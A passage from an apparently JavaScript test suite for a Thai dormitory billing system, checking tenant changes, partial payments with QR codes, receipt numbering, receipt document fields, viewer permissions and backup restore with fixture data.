    check('ร่างบิลผู้เช่าใหม่: หักเครดิต 100 บาท (เครดิตของตัวเอง)', [dN.creditApplied, dN.lines.filter(l => l.key === BILL_CREDIT_LINE_KEY).length], [10000, 1]);
    setTen(OLD);
    const d2 = DR(), o2 = out311();
    check('กลับเป็นผู้เช่าเดิม: ค่าปรับ+ยอดค้างเดิมกลับมา · เครดิตของผู้เช่าใหม่ไม่ตกมาที่ผู้เช่าเดิม · เตือนว่ามีของผู้เช่าอื่น',
      [!!d2.late, d2.prevDue.map(x => x.docNo), d2.credit, o2.credit, o2.outstanding, o2.otherCredit, o2.otherTenant.map(x => x.docNo)], [true, ['INV202610009003'], 0, 0, 400000, 10000, []]);
    check('ผู้เช่าเดิม: บิลของผู้เช่าใหม่ (ชำระแล้ว) ไม่โผล่เป็นยอดค้าง', o2.invoices.map(i => i.docNo), ['INV202610009003']);
    setTen(NEW);
    const cx = bs('billPay.cancel', { id: pr.data.payment.id, reason: 'ล้างทดสอบผู้เช่า' });
    check('ยกเลิกใบเสร็จของผู้เช่าใหม่ได้ (เครดิตคิดตามผู้จ่าย)', [cx.ok, payById(pr.data.payment.id).status], [true, 'ยกเลิก']);
    updateRow_(SHEETS.BILL_INVOICES, invById('BI-A0002')._row, Object.assign({}, invById('BI-A0002'), { status: 'ยกเลิก' }));
    setTen(OLD);
    check('คืนค่าเดิมแล้ว: บิลต้นทางผู้เช่าเดิมไม่เปลี่ยน', [invById('BI-L0003').status, invById('BI-L0003').total, out311().tenantChanged], [oldBefore.status, oldBefore.total, false]);
    // จับคู่สลิป: ไม่เสนอบิลของผู้เช่าเดิมให้ผู้เช่าปัจจุบัน
    setTen(NEW);
    const mt = bs('billPay.match', { amount: 400000, payDate: '2026-11-05' }).data.matches.filter(m => m.room === ROOM);
    setTen(OLD);
    const mo = bs('billPay.match', { amount: 400000, payDate: '2026-11-05' }).data.matches.filter(m => m.room === ROOM);
    check('จับคู่สลิป: เปลี่ยนผู้เช่าแล้วไม่เสนอบิลผู้เช่าเดิม · ผู้เช่าเดิมยังจับคู่ได้', [mt.length, mo.length], [0, 1]);

    // ---- ชำระในนามผู้เช่า: ผู้เช่าเดิมจ่ายค้างหลังย้ายออก (A) · เจ้าของแก้การสะกดชื่อ (B) ----
    {
      const NEW2 = 'ผู้เช่า 311 (สะกดใหม่)';
      const rec = (extra) => bs('billPay.record', Object.assign({ room: ROOM, payDate: '2026-11-05', amount: 1000, channel: 'เงินสด', confirm: true }, extra || {}));
      const al = (r) => JSON.parse(r.allocations).map(a => [a.invId, a.satang]);
      setTen(NEW);
      check('ตัวเลือก "ชำระในนาม": ผู้เช่าปัจจุบันก่อน แล้วชื่อบนบิลที่ยังค้าง', out311().payerOptions, [NEW, OLD]);
      setTen(OLD);
      check('ผู้เช่าปัจจุบันเป็นคนเดียวกับชื่อบนบิล → ไม่มีตัวเลือกให้เลือก (UI ไม่แสดงช่อง)', out311().payerOptions, [OLD]);
      setTen(NEW);
      const bad = rec({ payer: 'คนแปลกหน้า' });
      check('ชื่อที่ไม่ใช่ผู้เช่าปัจจุบัน/ผู้ค้างของห้อง → ปฏิเสธ · ไม่มีใบเสร็จเพิ่ม', [bad.ok, /ชำระในนามผู้เช่า/.test(bad.error)], [false, true]);
      const def = rec({ amount: 5000 }), dr = payById(def.data.payment.id);
      check('ไม่ระบุผู้จ่าย = ผู้เช่าปัจจุบันเหมือนเดิม (ไม่ตัดบิลผู้เช่าเดิม ส่วนเกินเป็นเครดิต)', [dr.payer, al(dr), dr.creditAdded], [NEW, [], 5000]);
      bs('billPay.cancel', { id: def.data.payment.id, reason: 'ล้างทดสอบ payer' });
      // A: ผู้เช่าเดิมย้ายออกแล้วมาจ่ายค้างในชื่อเดิม
      const a = rec({ amount: 400000, payer: OLD }), ar = payById(a.data.payment.id);
      check('A: ผู้เช่าเดิมจ่ายค้างในชื่อเดิม → ตัดบิลเดิมครบ ไม่กลายเป็นเครดิตของผู้เช่าใหม่', [a.ok, ar.payer, al(ar), ar.creditAdded, (billPayPaidMap_(readRows_(SHEETS.BILL_PAYMENTS))['BI-L0003'] || 0), out311().credit, out311().otherCredit], [true, OLD, [['BI-L0003', 400000]], 0, 400000, 0, 0]);
      check('A: ใบเสร็จแสดงชื่อผู้จ่าย', billPayDoc_({ ids: [a.data.payment.id], role: ROLE.ADMIN }).receipts[0].payer, OLD);
      bs('billPay.cancel', { id: a.data.payment.id, reason: 'ล้างทดสอบ A' });
      // ยืนยันรอตรวจโดยเลือกผู้จ่าย (บันทึกตอนรอตรวจใช้ผู้เช่าปัจจุบัน)
      const pd = rec({ amount: 100000, confirm: false });
      const cf = bs('billPay.confirm', { id: pd.data.payment.id, payer: OLD }), cr = payById(pd.data.payment.id);
      const cbad = bs('billPay.confirm', { id: rec({ amount: 100, confirm: false }).data.payment.id, payer: 'ไม่มีชื่อนี้' });
      check('ยืนยันรอตรวจโดยเลือกชื่อเดิม → ตัดบิลเดิม · ชื่อไม่ถูกต้อง → ปฏิเสธและยังรอตรวจ', [cf.ok, cr.payer, al(cr), cr.creditAdded, cbad.ok], [true, OLD, [['BI-L0003', 100000]], 0, false]);
      bs('billPay.reject', { id: readRows_(SHEETS.BILL_PAYMENTS).filter(r => r.status === 'รอตรวจ' && r.room === ROOM)[0].id, reason: 'ล้างทดสอบ' });
      // B: เจ้าของแก้การสะกดชื่อผู้เช่าในทะเบียนห้อง → บิลเก่า (สะกดเดิม) ยังตัดได้ด้วยการเลือกชื่อเดิม
      setTen(NEW2);
      const ob = out311();
      check('B: แก้สะกดชื่อ → บิลสะกดเดิมไม่นับเป็นค้างอัตโนมัติ แต่เลือกชื่อเดิมได้', [ob.outstanding, ob.payerOptions, ob.otherTenant.map(x => x.remaining)], [0, [NEW2, OLD], [300000]]);
      const b = rec({ amount: 300000, payer: OLD }), br = payById(b.data.payment.id);
      check('B: จ่ายในชื่อสะกดเดิม → ตัดบิลเดิมส่วนที่เหลือครบ', [br.payer, al(br), br.creditAdded, (billPayPaidMap_(readRows_(SHEETS.BILL_PAYMENTS))['BI-L0003'] || 0)], [OLD, [['BI-L0003', 300000]], 0, 400000]);
      bs('billPay.cancel', { id: b.data.payment.id, reason: 'ล้างทดสอบ B' });
      bs('billPay.cancel', { id: pd.data.payment.id, reason: 'ล้างทดสอบ B' });
      setTen(OLD);
    }

    // ---- 4. ดอกเบี้ยไม่ทบต้น: ฐานคิดไม่รวมบรรทัดค่าปรับในบิลต้นทาง ----
    {
      const cfgI = billInvLateCfg_(billBuildingValues_());
      const mkSrc = (total, lines) => ({ id: 'X1', docNo: 'INV-X1', month: '2026-10', dueDate: '2026-10-10', total, lines: JSON.stringify(lines) });
      const clean = billInvLateFor_(mkSrc(400000, [{ key: 'rent', satang: 400000 }]), 'ดอกเบี้ยผิดนัด', cfgI, [], '2026-11-20');
      const withLate = billInvLateFor_(mkSrc(440000, [{ key: 'rent', satang: 400000 }, { key: 'late', satang: 40000 }]), 'ดอกเบี้ยผิดนัด', cfgI, [], '2026-11-20');
      check('ดอกเบี้ย: บิลต้นทางที่มีค่าปรับรวมอยู่ คิดจากฐานไม่รวมค่าปรับ (ไม่ทบต้น)', [withLate.satang, withLate.satang === clean.satang, clean.satang > 0], [clean.satang, true, true]);
      const credit = billInvLateFor_(mkSrc(350000, [{ key: 'rent', satang: 400000 }, { key: 'credit', satang: -50000 }]), 'ดอกเบี้ยผิดนัด', cfgI, [], '2026-11-20');
      check('บรรทัดเครดิตยังนับ: ฐาน = ยอดบิลที่ค้างจริง (หลังหักเครดิต)', credit.satang, billInvLateFor_(mkSrc(350000, []), 'ดอกเบี้ยผิดนัด', cfgI, [], '2026-11-20').satang);
    }

    // ---- 2. QR/ยอดชำระบนบิลที่ออกแล้ว = ยอดบิล − ที่รับชำระแล้ว ----
    {
      const fileId = bs('billFile.save', { dataUrl: 'data:image/png;base64,' + Buffer.from('qr image 2').toString('base64') }).data.id;
      const acc = bs('billAccount.save', { record: { bank: 'ธนาคารทดสอบ QR', accountName: 'ชื่อบัญชี QR', accountNo: '5556667778', promptpayType: 'เบอร์โทร', promptpayId: '0811112222', qrImage: fileId } }).data;
      bs('billRoom.save', { rooms: [ROOM], patch: { accountId: acc.id } });
      updateRow_(SHEETS.BILL_INVOICES, invById('BI-L0003')._row, Object.assign({}, invById('BI-L0003'), { status: 'ยกเลิก' }));     // ให้ตัดบิลเดือน M ก่อน
      insertRow_(SHEETS.BILL_INVOICES, { id: 'BI-A0003', month: M, room: ROOM, tenant: OLD, status: 'ออกแล้ว', docNo: 'INV202611009003', issueDate: '2026-11-01', dueDate: '2026-11-10', lines: JSON.stringify([{ key: 'rent', label: 'ค่าเช่า', satang: 100000 }]), extras: '[]', note: '', subtotal: 100000, roundAdjust: 0, total: 100000, issuedBy: 'a', issuedAt: '2026-11-01T00:00:00.000Z', history: '[]', updatedAt: '2026-11-01T00:00:00.000Z' });
      const D = () => bs('billInv.doc', { month: M, rooms: [ROOM] }).data.bills[0];
      const qrFor = (sat) => JSON.stringify(billQrMatrix_(billPpPayload_('เบอร์โทร', '0811112222', sat)));
      const b0 = D();
      check('ยังไม่จ่าย: QR ตามยอดบิลเต็ม · ชำระแล้ว 0', [b0.pay.mode, JSON.stringify(b0.pay.qr.matrix) === qrFor(100000), b0.paidSatang, b0.remainingSatang, b0.pay.placeholder || ''], ['promptpay', true, 0, 100000, '']);
      const p1 = pay(30000, '2026-11-05');
      const b1 = D();
      check('จ่ายบางส่วน 300 บาท: QR ตามยอดคงเหลือ 700 บาท · แสดงชำระแล้ว/คงเหลือ', [b1.pay.mode, JSON.stringify(b1.pay.qr.matrix) === qrFor(70000), JSON.stringify(b1.pay.qr.matrix) === qrFor(100000), b1.total, b1.paidSatang, b1.remainingSatang, b1.remainingText], ['promptpay', true, false, 100000, 30000, 70000, billBahtText_(70000)]);
      const p2 = pay(70000, '2026-11-06');
      const b2 = D();
      check('จ่ายครบ: ไม่มี QR ทุกชนิด · ข้อความ "ชำระแล้ว" · คงเหลือ 0', [b2.pay.qr, b2.pay.qrImage, b2.pay.placeholder, b2.paidSatang, b2.remainingSatang, b2.total], [null, '', 'ชำระแล้ว', 100000, 0, 100000]);
      check('ใบเสร็จรอตรวจ (ยังไม่ยืนยัน) ไม่ลดยอด QR', (() => { bs('billPay.cancel', { id: p2.data.payment.id, reason: 'ทดสอบ QR ยกเลิก' }); const pp = pay(70000, '2026-11-07', false); const b = D(); return [b.remainingSatang, JSON.stringify(b.pay.qr.matrix) === qrFor(70000), pp.data.payment.status]; })(), [70000, true, 'รอตรวจ']);
      bs('billPay.reject', { id: readRows_(SHEETS.BILL_PAYMENTS).filter(r => r.status === 'รอตรวจ' && r.room === ROOM)[0].id, reason: 'ล้างทดสอบ QR' });
      const ui = fs.readFileSync(path.join(__dirname, '..', 'src', 'ui', 'InvoiceDoc.html'), 'utf8') + fs.readFileSync(path.join(__dirname, '..', 'src', 'ui', 'DocRender.html'), 'utf8');
      check('หน้าบิล A4 + รูปมือถือ/LINE ใช้ยอดคงเหลือ (remainingSatang) และแสดงชำระแล้ว', [/remainingSatang/.test(ui), /คงเหลือที่ต้องชำระ/.test(ui), /ชำระแล้ว/.test(ui), (ui.match(/b\.paidSatang > 0/g) || []).length >= 3], [true, true, true, true]);
      // ---- 3. Finance ของใบเสร็จถูกแก้/ลบนอกระบบ → เตือน ไม่ปฏิเสธ ----
      const rc = readRows_(SHEETS.BILL_PAYMENTS).filter(r => r.id === p1.data.payment.id)[0];
      check('ปกติ: ไม่มีคำเตือนรายรับหลุด (หน้าจ่ายบิล + รายงานเงินสด)', [bs('billPay.outstanding').data.financeDrift, bs('billReport.cash', { month: '2026-11' }).data.warnings], [[], []]);
      const fr = findRow_(SHEETS.FINANCE, rc.financeId);
      updateRow_(SHEETS.FINANCE, fr._row, Object.assign({}, fr, { amount: 12.34 }));
      const dr1 = bs('billPay.outstanding').data.financeDrift, rp1 = bs('billReport.cash', { month: '2026-11' }).data;
      check('แก้ยอดรายรับของใบเสร็จนอกระบบ → เตือนเลข RC ทั้งหน้าจ่ายบิลและรายงานเงินสด', [dr1, rp1.warnings.length, rp1.warnings[0].indexOf(rc.docNo) >= 0, rp1.financeDrift[0].issue], [[rc.docNo], 1, true, 'changed']);
      updateRow_(SHEETS.FINANCE, findRow_(SHEETS.FINANCE, rc.financeId)._row, Object.assign({}, findRow_(SHEETS.FINANCE, rc.financeId), { amount: 300 }));
      check('แก้กลับให้ตรง → คำเตือนหาย', bs('billPay.outstanding').data.financeDrift, []);
      const frow = findRow_(SHEETS.FINANCE, rc.financeId);
      deleteRow_(SHEETS.FINANCE, frow._row, frow);
      const rp2 = bs('billReport.cash', { month: '2026-11' }).data;
      check('ลบแถวรายรับของใบเสร็จ → เตือน (รายงานเงินสดยังแสดงคำเตือนแม้เดือนนั้นไม่มีรายการ)', [bs('billPay.outstanding').data.financeDrift, rp2.financeDrift.map(d => [d.docNo, d.issue]), rp2.warnings.length], [[rc.docNo], [[rc.docNo, 'missing']], 1]);
      const rptUi = fs.readFileSync(path.join(__dirname, '..', 'src', 'ui', 'Reports.html'), 'utf8'), pyUi = fs.readFileSync(path.join(__dirname, '..', 'src', 'ui', 'Payments.html'), 'utf8');
      check('หน้าจอแสดงคำเตือนรายรับหลุด (จ่ายบิล + รายงานเงินสด)', [/rpFinWarn/.test(rptUi), /pyFinWarn/.test(pyUi), /financeDrift/.test(pyUi)], [true, true, true]);
      const back = Object.assign({}, frow, { amount: 300 }); delete back._row; insertRow_(SHEETS.FINANCE, back);        // คืนแถว (id เดิม)
      check('คืนแถวรายรับแล้ว คำเตือนหาย', bs('billPay.outstanding').data.financeDrift, []);
      bs('billPay.cancel', { id: p1.data.payment.id, reason: 'ล้างทดสอบ' });
      updateRow_(SHEETS.BILL_INVOICES, invById('BI-A0003')._row, Object.assign({}, invById('BI-A0003'), { status: 'ยกเลิก' }));
      bs('billRoom.save', { rooms: [ROOM], patch: { accountId: '' } });
    }

    // ---- 5. เลข RC: ระดับเลขสูงสุดขยับหลังเขียนสำเร็จเท่านั้น ----
    {
      const month = '2026-12', hwBefore = billRcHwGet_(month);
      const origInsert = insertRow_, origUpdate = updateRow_;
      insertRow_ = (sheet, obj) => { if (sheet === SHEETS.BILL_PAYMENTS) throw new Error('จำลองเขียนใบเสร็จพลาด'); return origInsert(sheet, obj); };
      const finBefore = readRows_(SHEETS.FINANCE).length;
      const bad = bs('billPay.record', { room: ROOM, payDate: '2026-12-02', amount: 5000, channel: 'เงินสด', confirm: true });
      insertRow_ = origInsert;
      check('เขียนใบเสร็จพลาด: error · รายรับถูกถอน · ระดับเลขไม่ขยับ (ไม่มีเลขขาด)', [bad.ok, readRows_(SHEETS.FINANCE).length, billRcHwGet_(month)], [false, finBefore, hwBefore]);
      const nextExpected = billRcNextNo_(month, readRows_(SHEETS.BILL_PAYMENTS));
      const ok1 = bs('billPay.record', { room: ROOM, payDate: '2026-12-02', amount: 5000, channel: 'เงินสด', confirm: true });
      check('ครั้งต่อมาได้เลขเดิมที่ไม่ถูกใช้ · ระดับเลขขยับหลังสำเร็จ', [ok1.ok, ok1.data.payment.docNo, billRcHwGet_(month) === billRcSeqOf_(nextExpected, month)], [true, nextExpected, true]);
      // ยืนยันรายการรอตรวจ: updateRow_ พลาดก็ไม่ขยับระดับเลข
      const pend = bs('billPay.record', { room: ROOM, payDate: '2026-12-03', amount: 7000, channel: 'เงินสด', confirm: false });
      const hw2 = billRcHwGet_(month);
      updateRow_ = (sheet, rowNo, obj) => { if (sheet === SHEETS.BILL_PAYMENTS) throw new Error('จำลองอัปเดตพลาด'); return origUpdate(sheet, rowNo, obj); };
      const bad2 = bs('billPay.confirm', { id: pend.data.payment.id });
      updateRow_ = origUpdate;
      check('ยืนยันรอตรวจพลาด: error · ยังรอตรวจ · ระดับเลขไม่ขยับ', [bad2.ok, payById(pend.data.payment.id).status, billRcHwGet_(month)], [false, 'รอตรวจ', hw2]);
      const ok2 = bs('billPay.confirm', { id: pend.data.payment.id });
      check('ยืนยันซ้ำสำเร็จ: เลขต่อจากใบก่อนหน้า ไม่ขาด', [ok2.ok, billRcSeqOf_(ok2.data.payment.docNo, month) - billRcSeqOf_(ok1.data.payment.docNo, month)], [true, 1]);
      bs('billPay.cancel', { id: ok1.data.payment.id, reason: 'ล้างทดสอบเลข' });
      bs('billPay.cancel', { id: ok2.data.payment.id, reason: 'ล้างทดสอบเลข' });
    }
    setTen(OLD);
    reset();
  }
}
onCloudflare_ = _cfHost;

console.log('\n── 1e-3. ใบเสร็จ (เอกสาร) billPay.doc ──');
onCloudflare_ = () => true;
{
  const bs = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const vs = (action, p) => api(action, Object.assign({ _key: getSetting_('view_token', '') }, p || {}));
  const ROOM = '311';
  readRows_(SHEETS.BILL_PAYMENTS).forEach(r => { if (r.status === 'ยืนยันแล้ว' || r.status === 'รอตรวจ') updateRow_(SHEETS.BILL_PAYMENTS, r._row, Object.assign({}, r, { status: 'ยกเลิก' })); });
  readRows_(SHEETS.BILL_INVOICES).forEach(r => { if (r.status !== 'ยกเลิก') updateRow_(SHEETS.BILL_INVOICES, r._row, Object.assign({}, r, { status: 'ยกเลิก' })); });
  bs('billBuilding.save', { values: { bill_name: 'หอพักทดสอบ', bill_tax_id: '0105500000003', bill_address: 'ที่อยู่ทดสอบ', bill_phone: '020000000', bill_signer: 'ผู้รับเงินทดสอบ', bill_footer_receipt: 'ขอบคุณที่ชำระเงิน' } });
  insertRow_(SHEETS.BILL_INVOICES, { id: 'BI-D0001', month: '2026-10', room: ROOM, tenant: 'ผู้เช่า 311', status: 'ออกแล้ว', docNo: 'INV202610009101', issueDate: '2026-09-30', dueDate: '2026-10-10', lines: '[]', extras: '[]', note: '', subtotal: 100000, roundAdjust: 0, total: 100000, issuedBy: 'a', issuedAt: '2026-09-30T00:00:00.000Z', history: '[]', updatedAt: '2026-09-30T00:00:00.000Z' });
  const r1 = bs('billPay.record', { room: ROOM, payDate: '2026-10-05', amount: 150000, channel: 'เงินสด', confirm: true });
  const id1 = r1.data.payment.id, no1 = r1.data.payment.docNo;
  const doc = (ids, as) => (as || bs)('billPay.doc', { ids });
  const d = doc([id1]);
  const rc = d.ok && d.data.receipts[0];
  check('billPay.doc: ผู้ดูเรียกไม่ได้ · ไม่ใช่คำสั่งเขียน · ไม่ระบุใบ/เกิน 100 → ปฏิเสธ', [vs('billPay.doc', { ids: [id1] }).ok, WRITE_ACTIONS.test('billPay.doc'), doc([]).ok, doc(new Array(101).fill(id1)).ok], [false, false, false, false]);
  check('ม.105 ทวิ: ชื่อ+เลขผู้เสียภาษีผู้ออก · เลขที่ · วันที่ · จำนวนเงิน (ตัวเลข+ตัวหนังสือ)', [d.data.header.name, d.data.header.taxId, rc.docNo, rc.payDate, rc.amount, rc.amountText], ['หอพักทดสอบ', '0105500000003', no1, '2026-10-05', 150000, billBahtText_(150000)]);
  check('หัวเอกสารมีที่อยู่/โทร · ข้อความท้ายใบเสร็จ · ผู้รับเงิน', [d.data.header.address, d.data.header.phone, d.data.header.footer, rc.receiver], ['ที่อยู่ทดสอบ', '020000000', 'ขอบคุณที่ชำระเงิน', 'ผู้รับเงินทดสอบ']);
  check('ตารางตัดบิล: INV · เดือน · จำนวน + เครดิตยกไป', [rc.allocations.map(a => [a.docNo, a.month, a.satang]), rc.creditAdded, rc.room, rc.channel], [[['INV202610009101', '2026-10', 100000]], 50000, ROOM, 'เงินสด']);
  check('ไม่มี QR / ไม่มีเลขบัญชีเต็มในข้อมูลใบเสร็จ', [JSON.stringify(rc).indexOf('qr') < 0, 'accountNo' in rc, rc.cancelled, rc.replacesDocNo], [true, false, false, '']);
  bs('billPay.cancel', { id: id1, reason: 'กรอกผิด' });
  const dc = doc([id1]).data.receipts[0];
  check('ใบยกเลิก: ยังมีเลขที่เดิม + ธง cancelled + เหตุผล', [dc.docNo, dc.cancelled, dc.cancelReason, dc.status], [no1, true, 'กรอกผิด', 'ยกเลิก']);
  const r2 = bs('billPay.record', { room: ROOM, payDate: '2026-10-05', amount: 150000, channel: 'เงินสด', confirm: true, replacesDocNo: no1 });
  const dr2 = doc([r2.data.payment.id]).data.receipts[0];
  check('ใบออกแทน: อ้างเลขใบเดิม · เลขที่ใหม่ไม่ซ้ำ', [dr2.replacesDocNo, dr2.docNo !== no1], [no1, true]);
  const pend = bs('billPay.record', { room: ROOM, payDate: '2026-10-06', amount: 1000, channel: 'เงินสด', confirm: false });
  const dm = doc([pend.data.payment.id, 'ไม่มีจริง', r2.data.payment.id]).data;
  check('รอตรวจ/ไม่พบ → ข้าม พร้อมเหตุผล · ใบที่ออกได้ยังคืนมา', [dm.receipts.length, dm.skipped.length], [1, 2]);
  bs('billPay.reject', { id: pend.data.payment.id, reason: 'ล้าง' });
  bs('billPay.cancel', { id: r2.data.payment.id, reason: 'ล้างทดสอบ' });
  updateRow_(SHEETS.BILL_INVOICES, findRow_(SHEETS.BILL_INVOICES, 'BI-D0001')._row, Object.assign({}, findRow_(SHEETS.BILL_INVOICES, 'BI-D0001'), { status: 'ยกเลิก' }));
}
onCloudflare_ = _cfHost;

console.log('\n── 1e-4. รอบแก้หลังตรวจ: รายรับผูกใบเสร็จ · สลิป · ผู้ดู · กู้คืน ──');
onCloudflare_ = () => true;
{
  const bs = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const vs = (action, p) => api(action, Object.assign({ _key: getSetting_('view_token', '') }, p || {}));
  const ROOM = '311';
  readRows_(SHEETS.BILL_PAYMENTS).forEach(r => { if (r.status === 'ยืนยันแล้ว' || r.status === 'รอตรวจ') updateRow_(SHEETS.BILL_PAYMENTS, r._row, Object.assign({}, r, { status: 'ยกเลิก' })); });
  readRows_(SHEETS.BILL_INVOICES).forEach(r => { if (r.status !== 'ยกเลิก') updateRow_(SHEETS.BILL_INVOICES, r._row, Object.assign({}, r, { status: 'ยกเลิก' })); });
  readRows_(SHEETS.BILL_ACCOUNTS).forEach(a => { if (a.isDefault === true) updateRow_(SHEETS.BILL_ACCOUNTS, a._row, Object.assign({}, a, { isDefault: false })); });
  const acc = bs('billAccount.save', { record: { bank: 'ธนาคารทดสอบ', accountName: 'บัญชีทดสอบรอบแก้', accountNo: '1234566789', promptpayType: 'ไม่มี', isDefault: true } }).data.id;
  insertRow_(SHEETS.BILL_INVOICES, { id: 'BI-E0001', month: '2026-10', room: ROOM, tenant: 'ผู้เช่า 311', status: 'ออกแล้ว', docNo: 'INV202610009201', issueDate: '2026-09-30', dueDate: '2026-10-10', lines: '[]', extras: '[]', note: '', subtotal: 200000, roundAdjust: 0, total: 200000, issuedBy: 'a', issuedAt: '2026-09-30T00:00:00.000Z', history: '[]', updatedAt: '2026-09-30T00:00:00.000Z' });

  // ข้อ 5: สลิปที่มีเลขอ้างอิง + โอน → ห้ามยืนยันทันที (ต้องผ่านรอตรวจ) · เงินสด/ไม่มีเลขอ้างอิงได้
  const rf = bs('billPay.record', { room: ROOM, payDate: '2026-10-05', amount: 200000, channel: 'โอน', accountId: acc, slipRef: 'REFE4A0000001', confirm: true });
  check('โอน + เลขอ้างอิงสลิป + ยืนยันทันที → ปฏิเสธ', [rf.ok, /รอตรวจ/.test(rf.error || '')], [false, true]);
  const pd = bs('billPay.record', { room: ROOM, payDate: '2026-10-05', amount: 200000, channel: 'โอน', accountId: acc, slipRef: 'REFE4A0000001', confirm: false });
  check('บันทึกเป็นรอตรวจได้ แล้วกดยืนยันที่แท็บรอตรวจได้', [pd.ok, bs('billPay.confirm', { id: pd.data.payment.id }).ok], [true, true]);
  const rc1 = readRows_(SHEETS.BILL_PAYMENTS).filter(r => r.id === pd.data.payment.id)[0];

  // ข้อ 1: รายรับที่ผูกใบเสร็จ แก้/ลบทางหน้ารายรับ-รายจ่ายไม่ได้ (ทาง API เท่านั้น)
  const finRow = findRow_(SHEETS.FINANCE, rc1.financeId);
  const fs = bs('finance.save', { record: Object.assign({}, finRow, { amount: 1 }) });
  const fd = bs('finance.delete', { id: rc1.financeId });
  check('finance.save/delete ของรายรับที่ผูกใบเสร็จ → ปฏิเสธ พร้อมบอกเลข RC', [fs.ok, fd.ok, (fs.error || '').indexOf(rc1.docNo) > 0, (fd.error || '').indexOf('ยกเลิกที่หน้าจ่ายบิล') > 0], [false, false, true, true]);
  check('รายรับยังอยู่ครบ ยอดไม่เปลี่ยน', Number(findRow_(SHEETS.FINANCE, rc1.financeId).amount), 2000);
  check('finance.list ใส่ rcNo ให้แถวที่ผูกใบเสร็จ', bs('finance.list', { year: 'all' }).data.filter(r => r.id === rc1.financeId)[0].rcNo, rc1.docNo);
  const other = bs('finance.save', { record: { date: '2026-10-06', flow: 'รายจ่าย', kind: 'ค่าไฟฟ้า', amount: 10, channel: 'เงินสด', note: 'ทดสอบรายการทั่วไป' } });
  check('รายรับ/รายจ่ายทั่วไปยังแก้-ลบได้ตามเดิม', [other.ok, bs('finance.delete', { id: other.data.id }).ok], [true, true]);
  // ข้อ 10: รายงานรายเดือนนับรายรับจากใบเสร็จถูกเดือน (ใช้วันที่ ไม่ใช่ช่องรอบบิล) · รอบบิลเก่าเป็นข้อความอิสระอยู่ร่วมกันได้
  const oldFin = bs('finance.save', { record: { date: '2026-10-07', flow: 'รายรับ', kind: 'รายรับค่าเช่า', amount: 100, billMonth: 'ก.ย. 2569', channel: 'เงินสด', note: 'แถวเก่ารอบบิลข้อความ' } });
  const oct = financeSummary_('2026').byMonth.filter(m => m.month === 10)[0];
  check('สรุปรายเดือน: รายรับเดือน ต.ค. รวมใบเสร็จ (YYYY-MM) และแถวเก่า (ข้อความอิสระ)', [oct.income >= 2100, findRow_(SHEETS.FINANCE, rc1.financeId).billMonth, findRow_(SHEETS.FINANCE, oldFin.data.id).billMonth], [true, '2026-10', 'ก.ย. 2569']);
  bs('finance.delete', { id: oldFin.data.id });

  // ข้อ 7: ผู้ดูไม่เห็นผู้ยืนยัน/ผู้ยกเลิก/เหตุผลยกเลิก
  bs('billPay.cancel', { id: rc1.id, reason: 'เหตุผลลับทดสอบ' });
  const vl = vs('billPay.list', {}).data.payments.filter(r => r.id === rc1.id)[0];
  const al = bs('billPay.list', {}).data.payments.filter(r => r.id === rc1.id)[0];
  check('ผู้ดูไม่เห็น confirmedBy/cancelledBy/cancelReason (ผู้แก้ไขเห็น)', [vl.confirmedBy, vl.cancelledBy, vl.cancelReason, !!al.cancelReason], ['', '', '', true]);
  check('รายรับถูกลบตอนยกเลิกใบเสร็จ → ลบ/แก้ทางหน้ารายรับไม่ติดข้อห้ามอีก (ไม่มีแถว)', findRow_(SHEETS.FINANCE, rc1.financeId), null);

  // ข้อ 3: เตือนเมื่อหัวใบเสร็จขาดชื่อ/เลขผู้เสียภาษี
  const bsave = (v) => bs('billBuilding.save', { values: v });
  bsave({ bill_name: 'หอทดสอบรอบแก้', bill_tax_id: '0105500000003' });
  const rcA = bs('billPay.record', { room: ROOM, payDate: '2026-10-08', amount: 100000, channel: 'เงินสด', confirm: true }).data.payment;
  check('ตั้งชื่อ+เลขผู้เสียภาษีครบ → billPay.doc ไม่มีคำเตือน', bs('billPay.doc', { ids: [rcA.id] }).data.warnings, []);
  bsave({ bill_tax_id: '' });
  const w1 = bs('billPay.doc', { ids: [rcA.id] }).data.warnings;
  check('ไม่มีเลขผู้เสียภาษี → คำเตือน 1 ข้อ ระบุเลขผู้เสียภาษี', [w1.length, /เลขประจำตัวผู้เสียภาษี/.test(w1[0] || '')], [1, true]);
  bsave({ bill_tax_id: '0105500000003' });

  // ข้อ 6: กู้คืน (replace) จากไฟล์สำรอง → สถานะชำระ + เลขสูงสุดของ RC ยังถูกต้อง
  const rcB = bs('billPay.record', { room: ROOM, payDate: '2026-10-09', amount: 50000, channel: 'เงินสด', confirm: true }).data.payment;
  const dumpR = exportAll_();
  const paidBefore = JSON.stringify(billPayPaidMap_(readRows_(SHEETS.BILL_PAYMENTS)));
  const seqOf = (no) => Number(no.slice(-6));
  const noHw = (n) => PropertiesService.getScriptProperties().deleteProperty('BILL_RC_HW_202610');
  const stat = importAll_({ data: dumpR, mode: 'replace' });
  check('กู้คืนแบบแทนที่: ยอดที่ชำระแล้วต่อบิลเท่าเดิม · จำนวนใบรับเงินเท่าเดิม · ไม่มีคำเตือนใบเสร็จ', [JSON.stringify(billPayPaidMap_(readRows_(SHEETS.BILL_PAYMENTS))), readRows_(SHEETS.BILL_PAYMENTS).length, stat['คำเตือนใบเสร็จ']], [paidBefore, dumpR.sheets[SHEETS.BILL_PAYMENTS].length, undefined]);
  const rcC = bs('billPay.record', { room: ROOM, payDate: '2026-10-10', amount: 10000, channel: 'เงินสด', confirm: true }).data.payment;
  check('หลังกู้คืน เลขใบเสร็จถัดไปต่อจากเลขสูงสุด (ไม่ซ้ำ ไม่ย้อน)', seqOf(rcC.docNo) > seqOf(rcB.docNo), true);
  noHw();                                   // เครื่องใหม่ที่ไม่มีระดับเลขเดิม → ต้องอ่านจากแถวที่กู้คืนมา
  importAll_({ data: dumpR, mode: 'replace' });
  const rcD = bs('billPay.record', { room: ROOM, payDate: '2026-10-11', amount: 10000, channel: 'เงินสด', confirm: true }).data.payment;
  check('กู้คืนบนเครื่องที่ไม่มีระดับเลข → เลขถัดไปยังมากกว่าเลขสูงสุดในไฟล์', seqOf(rcD.docNo) > seqOf(rcB.docNo), true);

  // ข้อ 11: รายรับอ้าง RC ที่ไม่มีใบ → คำเตือนบรรทัดเดียวในผลกู้คืน
